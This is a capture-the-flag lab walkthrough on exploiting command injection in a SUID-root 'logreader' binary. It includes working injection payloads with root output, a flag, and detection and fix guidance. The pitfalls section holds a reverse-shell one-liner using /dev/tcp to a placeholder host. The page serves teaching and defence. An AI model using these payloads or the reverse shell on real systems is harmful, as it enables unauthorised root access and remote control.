# C01 · Station D — Command Injection in a Custom SUID Binary · ★★☆☆

> **Chapter:** [[Chapter-01-Overview]] · **Next:** [[C01-Station-E-Shared-Object-Hijack]]
> **Host:** `hollow-fileproc-01` (`target-suid`) · **Target:** `/usr/local/bin/logreader` (SUID root)
> **The bug:** a SUID-root tool pastes your argument into a `system()` string → a `;` turns the rest into a root command.

`logreader` builds `/bin/cat /var/log/<your input>` and hands it to a shell with no sanitising — so shell metacharacters in your "filename" run as root. The sudo-script cousin is [[C03-Station-E-Eval-Injection]].

---

## 1. Exploit — do this first

```bash
labuser1@target-suid:~$ /usr/local/bin/logreader 'x; /bin/bash'
/bin/cat: /var/log/x: No such file or directory
root@target-suid:/home/labuser1# id
uid=0(root) gid=0(root) groups=0(root),1001(labuser1)
root@target-suid:/home/labuser1# cat /root/flag.txt
R2R{su1d_b1ts_are_forever_check_your_perms}
```

| Token | What it does |
|---|---|
| `/usr/local/bin/logreader` | SUID root; it runs `setuid(0); setgid(0)` then `system("/bin/cat /var/log/" + argv[1])` |
| `'…'` | single quotes so **your** shell passes the `;` through literally |
| `x` | the "filename"; `/bin/cat /var/log/x` fails harmlessly (no such file) |
| `; /bin/bash` | the `;` ends the cat command; `/bin/bash` is a second command, run as root |

---

## 2. How you find it

```bash
labuser1@target-suid:~$ ls -l /usr/local/bin/logreader
-rwsr-xr-x 1 root root 16248 ... /usr/local/bin/logreader
labuser1@target-suid:~$ /usr/local/bin/logreader test
/bin/cat: /var/log/test: No such file or directory
labuser1@target-suid:~$ strings /usr/local/bin/logreader | grep -E '/var/log|usage:'
/bin/cat /var/log/%s
usage: %s <logfile>
```

`find / -perm -4000 -type f 2>/dev/null` lists it among the SUID files. The error leaks the command shape — it prepends `/var/log/` to your input and runs `/bin/cat`. `strings` confirms `/bin/cat /var/log/%s`: a `%s` where `argv[1]` gets pasted, then handed to a shell.

---

## 3. Why it works

`system("/bin/cat /var/log/" + argv[1])` with no quoting = your input is shell code. `system()` runs `/bin/sh -c "<string>"`; the shell parses `;`, so your argument becomes a second command. The binary already ran `setuid(0); setgid(0)`, so that command is fully root — no `-p` needed (unlike [[C01-Station-A-GTFOBins-find]], where `find` never setuids).

Swap the payload and watch root run it:

```bash
labuser1@target-suid:~$ /usr/local/bin/logreader 'x; id'
/bin/cat: /var/log/x: No such file or directory
uid=0(root) gid=0(root) groups=0(root),1001(labuser1)
```

---

## 4. Pitfalls

- **Not quoting the argument** — `logreader x; /bin/bash` runs `x` in *your own* shell. Wrap the payload in `'single quotes'`.
- **Double quotes with `$(…)` or backticks** — they expand in *your* shell first. Use single quotes for anything with `$`, `` ` ``, or `!`.
- **`&&` doesn't fire** — `'x && /bin/bash'` runs bash only if `cat` *succeeds*; `cat` fails, so it's skipped. `;`, `|`, `||`, `$(…)`, and backticks all work.
- **No TTY** — if you reached this without a terminal, `/bin/bash` may exit at once; pivot to a reverse shell: `'x; bash -c "bash -i >& /dev/tcp/IP/PORT 0>&1"'`.

---

## 5. Detect & fix

- **Detect:** static — grep for `system`/`popen`/`exec*` fed a string built with `snprintf`/`strcat`/`sprintf` from user input (Semgrep `p/command-injection`). Runtime — `auditd` on `execve` from the SUID binary showing unexpected children. Full rules in [[Blue-Team-Playbook]].
- **Fix:** strip the bit (`chmod 0755 /usr/local/bin/logreader`); in code, never build shell strings from input — use `execve` with an argument **vector** (`{"/bin/cat", path, NULL}`), validate the filename against an allow-list, and drop root the moment the file is open.

---

## 6. What you learned

- Any shell-exec of user text is a command-injection primitive — `system()`, `popen()`, `os.system`, Node's `child_process.exec`, unquoted `$VAR` in scripts. The same bug class appears in [[C02-Station-B-Writable-Sourced-Config]] and [[C03-Station-E-Eval-Injection]].
- `system()` is a shell call, not a function call — assume metacharacters work until you've proven otherwise.
- SUID + `setuid(0)` = full root, so no `-p` here; compare [[C01-Station-A-GTFOBins-find]], where you supply `-p` yourself. Reading the binary tells you which case you're in.

> Next: [[C01-Station-E-Shared-Object-Hijack]] · Related: [[SUID-Privesc-Reference]] · [[Blue-Team-Playbook]]
